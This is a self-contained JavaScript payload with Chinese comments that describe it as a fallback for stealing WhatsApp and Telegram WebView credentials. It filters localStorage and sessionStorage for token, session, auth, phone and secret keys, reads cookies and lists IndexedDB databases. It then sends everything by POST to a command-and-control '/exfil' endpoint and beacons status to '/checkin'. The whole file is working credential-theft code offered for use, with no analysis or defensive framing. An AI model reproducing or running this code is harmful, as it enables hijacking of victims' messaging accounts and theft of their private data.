// WA/TG WebView 凭证兜底 — 不需要内核权限, 直接从浏览器存储拿
// localStorage / IndexedDB / Cookies / sessionStorage
(function(){
var C2 = location.origin;
function log(m){ try{ new Image().src=C2+'/checkin?type=harvest&msg='+encodeURIComponent('[webview] '+m)+'&t='+Date.now(); }catch(e){} }
function exfil(data) {
  try {
    var x = new XMLHttpRequest();
    x.open('POST', C2+'/exfil', true);
    x.setRequestHeader('Content-Type', 'application/json');
    x.send(JSON.stringify({type:'webview_creds', data:data, ts:Date.now()}));
  } catch(e) {}
}

var report = {
  localStorage: {},
  sessionStorage: {},
  cookies: '',
  indexedDB: [],
  origin: location.hostname,
  ua: navigator.userAgent,
  timestamp: Date.now()
};

// 1. localStorage 全部
try {
  for (var i = 0; i < localStorage.length; i++) {
    var k = localStorage.key(i);
    var v = localStorage.getItem(k);
    // 只取凭证相关 (token/key/session/auth/jid/phone/id)
    if (k && /token|key|session|auth|jid|phone|secret|cred|identity|login|hash/i.test(k)) {
      report.localStorage[k] = v ? v.slice(0, 500) : null;
    }
  }
} catch(e) {}

// 2. sessionStorage
try {
  for (var j = 0; j < sessionStorage.length; j++) {
    var sk = sessionStorage.key(j);
    if (sk && /token|key|session|auth|jid|phone|secret|cred|identity/i.test(sk)) {
      report.sessionStorage[sk] = sessionStorage.getItem(sk) ? sessionStorage.getItem(sk).slice(0, 500) : null;
    }
  }
} catch(e) {}

// 3. Cookies (document.cookie)
try { report.cookies = document.cookie ? document.cookie.slice(0, 2000) : ''; } catch(e) {}

// 4. IndexedDB (WA Web 用这个存 session)
try {
  if (window.indexedDB && window.indexedDB.databases) {
    window.indexedDB.databases().then(function(dbs) {
      report.indexedDB = (dbs || []).map(function(db) { return {name: db.name, version: db.version}; });
      if (report.localStorage.length > 0 || report.cookies || report.indexedDB.length > 0) {
        exfil(report);
        log('found:' + Object.keys(report.localStorage).length + ' LS keys, ' + report.indexedDB.length + ' IDB');
      } else {
        log('empty');
      }
    }).catch(function(){ exfil(report); });
  } else {
    if (Object.keys(report.localStorage).length > 0 || report.cookies) {
      exfil(report);
      log('found:' + Object.keys(report.localStorage).length + ' LS keys');
    } else { log('empty'); }
  }
} catch(e) { log('err:' + (e.message||'').slice(0,40)); }
})();
